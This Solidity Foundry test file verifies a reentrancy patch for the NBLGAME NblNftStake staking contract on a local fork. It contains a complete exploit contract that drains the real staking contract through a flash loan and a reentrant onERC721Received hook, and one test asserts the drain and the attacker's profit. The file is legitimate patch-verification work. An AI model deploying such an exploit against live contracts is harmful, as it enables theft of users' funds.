// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the NBLGAME (NblNftStake, Jan 2024) ERC-721 reentrancy.
//
// The fix (patch/fix.diff): withdrawNft() and emergencyWithdraw() carry the
// `nonReentrant` modifier of the ReentrancyGuard that NblNftStake already inherits.
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/NblNftStake.sol) compiled with the on-chain contract's exact compiler
// settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is the
// same code the EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-01-NBLGAME_exp --match-path test/NBLGAME_patch.sol -vv

interface INblNftStakeP {
    function unlockSlot() external;
    function depositNft(uint256 _tokenid, uint256 _index) external;
    function depositNbl(uint256 _index, uint256 _amount) external;
    function withdrawNft(uint256 _index) external;
    function emergencyWithdraw() external;
    function calcDiscount(uint256 begin, uint256 amount) external view returns (uint256);
    function community() external view returns (address);
    function userStakeInfo(address user, uint256 index)
        external
        view
        returns (uint256 nftTokenId, uint256 inscriptionId, uint256 nblStakeAmount, uint256 begin);
}

interface IRouterV3P {
    struct ExactInputSingleParams {
        address tokenIn;
        address tokenOut;
        uint24 fee;
        address recipient;
        uint256 amountIn;
        uint256 amountOutMinimum;
        uint160 sqrtPriceLimitX96;
    }

    function exactInputSingle(ExactInputSingleParams memory params) external payable returns (uint256 amountOut);
}

IERC721 constant P_NBF = IERC721(0x534e1a8a89548C44BE7abA1c3c27951801940C10);
IERC20 constant P_NBL = IERC20(0x4B03afC91295ed778320c2824bAd5eb5A1d852DD);
IERC20 constant P_USDT = IERC20(0x94b008aA00579c1307B0EF2c499aD98a8ce58e58);
IERC20 constant P_WETH = IERC20(0x4200000000000000000000000000000000000006);
Uni_Pair_V3 constant P_POOL = Uni_Pair_V3(0xfAF037caAfA9620bFAebc04C298Bf4A104963613);
IRouterV3P constant P_ROUTER = IRouterV3P(0x68b3465833fb72A70ecDF485E0e4C7bD8665Fc45);
INblNftStakeP constant P_STAKE = INblNftStakeP(0x5499178919C79086fd580d6c5f332a4253244D91);

/// The DeFiHackLabs attack from test/NBLGAME_exp.sol (flash callback + ERC-721 hook),
/// moved into its own contract so it can run against both versions. It must already
/// hold NFT 737 when run() is called.
contract NBLAttacker {
    bool private reenter = true;

    function run() external {
        P_POOL.flash(address(this), P_NBL.balanceOf(address(P_STAKE)), 0, "");
        _swap(address(P_USDT), (P_NBL.balanceOf(address(this)) * 9) / 10);
        _swap(address(P_WETH), P_NBL.balanceOf(address(this)));
    }

    function uniswapV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        P_NBL.approve(address(P_ROUTER), type(uint256).max);
        P_NBL.approve(address(P_STAKE), type(uint256).max);
        uint256 returnAmount = P_NBL.balanceOf(address(P_STAKE));

        P_NBF.setApprovalForAll(address(P_STAKE), true);
        P_STAKE.unlockSlot();
        P_STAKE.depositNft(737, 0);
        P_STAKE.depositNbl(0, P_NBL.balanceOf(address(this)));
        P_STAKE.withdrawNft(0); // re-entered from onERC721Received below

        P_NBL.transfer(address(P_POOL), returnAmount + fee0);
    }

    function onERC721Received(address, address, uint256, bytes calldata) external returns (bytes4) {
        if (reenter) {
            reenter = false;
            P_NBF.transferFrom(address(this), address(P_STAKE), 737);
            P_STAKE.withdrawNft(0);
            P_STAKE.depositNft(737, 0);
        }
        return this.onERC721Received.selector;
    }

    function _swap(address tokenOut, uint256 amountIn) internal {
        P_ROUTER.exactInputSingle(
            IRouterV3P.ExactInputSingleParams({
                tokenIn: address(P_NBL),
                tokenOut: tokenOut,
                fee: 3000,
                recipient: address(this),
                amountIn: amountIn,
                amountOutMinimum: 0,
                sqrtPriceLimitX96: 0
            })
        );
    }
}

contract NBLGAMEPatchTest is Test {
    address constant MAIN_ATTACK_CONTRACT = 0xE4D41BDD6459198B33Cc795ff280cEE02d91087b;
    address constant EXPLOITER_EOA = 0x1FD0a6A5e232EebA8020A40535AD07013Ec4ef12;
    uint256 constant NFT_ID = 737;
    string constant PATCHED_RUNTIME = "patch/runtime/0x5499178919c79086fd580d6c5f332a4253244d91.hex";

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8550", 115_293_068);
        vm.label(address(P_STAKE), "NblNftStake");
        vm.label(address(P_NBL), "NBL");
        vm.label(address(P_NBF), "NBF");
    }

    function _applyPatch() internal {
        vm.etch(address(P_STAKE), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Same first step as the PoC: NFT 737 leaves the historical attack contract.
    function _giveNft(address to) internal {
        vm.prank(MAIN_ATTACK_CONTRACT, EXPLOITER_EOA);
        P_NBF.transferFrom(MAIN_ATTACK_CONTRACT, to, NFT_ID);
        assertEq(P_NBF.ownerOf(NFT_ID), to);
    }

    /// Control: the unpatched contract pays the deposit out twice and loses its P_NBL.
    function test_vulnerable_exploitDrainsStake() public {
        uint256 stakeBefore = P_NBL.balanceOf(address(P_STAKE));
        NBLAttacker attacker = new NBLAttacker();
        _giveNft(address(attacker));

        attacker.run();

        uint256 stakeAfter = P_NBL.balanceOf(address(P_STAKE));
        emit log_named_decimal_uint("vulnerable: NblNftStake NBL before", stakeBefore, 18);
        emit log_named_decimal_uint("vulnerable: NblNftStake NBL after", stakeAfter, 18);
        emit log_named_decimal_uint("vulnerable: attacker USDT", P_USDT.balanceOf(address(attacker)), 6);
        emit log_named_decimal_uint("vulnerable: attacker WETH", P_WETH.balanceOf(address(attacker)), 18);
        assertEq(stakeAfter, 0, "stake contract's NBL is drained");
        assertGt(P_USDT.balanceOf(address(attacker)), 160_000e6, "attacker profits > 160k USDT");
    }

    /// The patched contract: the re-entrant withdrawNft() reverts, nothing is paid twice.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 stakeBefore = P_NBL.balanceOf(address(P_STAKE));
        NBLAttacker attacker = new NBLAttacker();
        _giveNft(address(attacker));

        vm.expectRevert("ReentrancyGuard: reentrant call");
        attacker.run();

        emit log_named_decimal_uint("patched: NblNftStake NBL before", stakeBefore, 18);
        emit log_named_decimal_uint("patched: NblNftStake NBL after", P_NBL.balanceOf(address(P_STAKE)), 18);
        assertEq(P_NBL.balanceOf(address(P_STAKE)), stakeBefore, "stake contract keeps its NBL");
        assertEq(P_USDT.balanceOf(address(attacker)), 0, "attacker gets no USDT");
        assertEq(P_WETH.balanceOf(address(attacker)), 0, "attacker gets no WETH");
        assertEq(P_NBL.balanceOf(address(attacker)), 0, "attacker gets no NBL");
    }

    /// The patch keeps staking working: an honest user stakes an NFT + P_NBL and
    /// withdraws both exactly once (minus the protocol's early-withdrawal discount).
    function test_patched_stakeAndWithdrawStillWork() public {
        _applyPatch();
        address alice = makeAddr("alice");
        uint256 amount = 1_000_000e18;
        _giveNft(alice);
        vm.prank(address(P_POOL));
        P_NBL.transfer(alice, amount);
        uint256 stakeBefore = P_NBL.balanceOf(address(P_STAKE));
        address community = P_STAKE.community();
        uint256 communityBefore = P_NBL.balanceOf(community);

        vm.startPrank(alice);
        P_NBF.setApprovalForAll(address(P_STAKE), true);
        P_NBL.approve(address(P_STAKE), amount);
        P_STAKE.unlockSlot();
        P_STAKE.depositNft(NFT_ID, 0);
        P_STAKE.depositNbl(0, amount);
        vm.stopPrank();

        (uint256 tokenId,, uint256 staked, uint256 begin) = P_STAKE.userStakeInfo(alice, 0);
        assertEq(tokenId, NFT_ID);
        assertEq(staked, amount);
        assertEq(P_NBF.ownerOf(NFT_ID), address(P_STAKE));
        assertEq(P_NBL.balanceOf(address(P_STAKE)), stakeBefore + amount);

        uint256 discount = P_STAKE.calcDiscount(begin, amount);
        vm.prank(alice);
        P_STAKE.withdrawNft(0);

        emit log_named_decimal_uint("patched: alice NBL back", P_NBL.balanceOf(alice), 18);
        emit log_named_decimal_uint("patched: early-withdraw discount to community", discount, 18);
        assertEq(P_NBF.ownerOf(NFT_ID), alice, "NFT returned");
        assertEq(P_NBL.balanceOf(alice), amount - discount, "deposit returned once, minus discount");
        assertEq(P_NBL.balanceOf(community), communityBefore + discount, "discount to community");
        assertEq(P_NBL.balanceOf(address(P_STAKE)), stakeBefore, "stake contract back to its prior balance");
        (tokenId,, staked,) = P_STAKE.userStakeInfo(alice, 0);
        assertEq(tokenId, 0);
        assertEq(staked, 0);
    }

    /// emergencyWithdraw (also guarded now) still returns a user's NFT and P_NBL.
    function test_patched_emergencyWithdrawStillWorks() public {
        _applyPatch();
        address bob = makeAddr("bob");
        uint256 amount = 500_000e18;
        _giveNft(bob);
        vm.prank(address(P_POOL));
        P_NBL.transfer(bob, amount);
        uint256 stakeBefore = P_NBL.balanceOf(address(P_STAKE));

        vm.startPrank(bob);
        P_NBF.setApprovalForAll(address(P_STAKE), true);
        P_NBL.approve(address(P_STAKE), amount);
        P_STAKE.unlockSlot();
        P_STAKE.depositNft(NFT_ID, 0);
        P_STAKE.depositNbl(0, amount);
        P_STAKE.emergencyWithdraw();
        vm.stopPrank();

        assertEq(P_NBF.ownerOf(NFT_ID), bob, "NFT returned");
        assertEq(P_NBL.balanceOf(bob), amount, "full deposit returned");
        assertEq(P_NBL.balanceOf(address(P_STAKE)), stakeBefore, "stake contract back to its prior balance");
    }
}
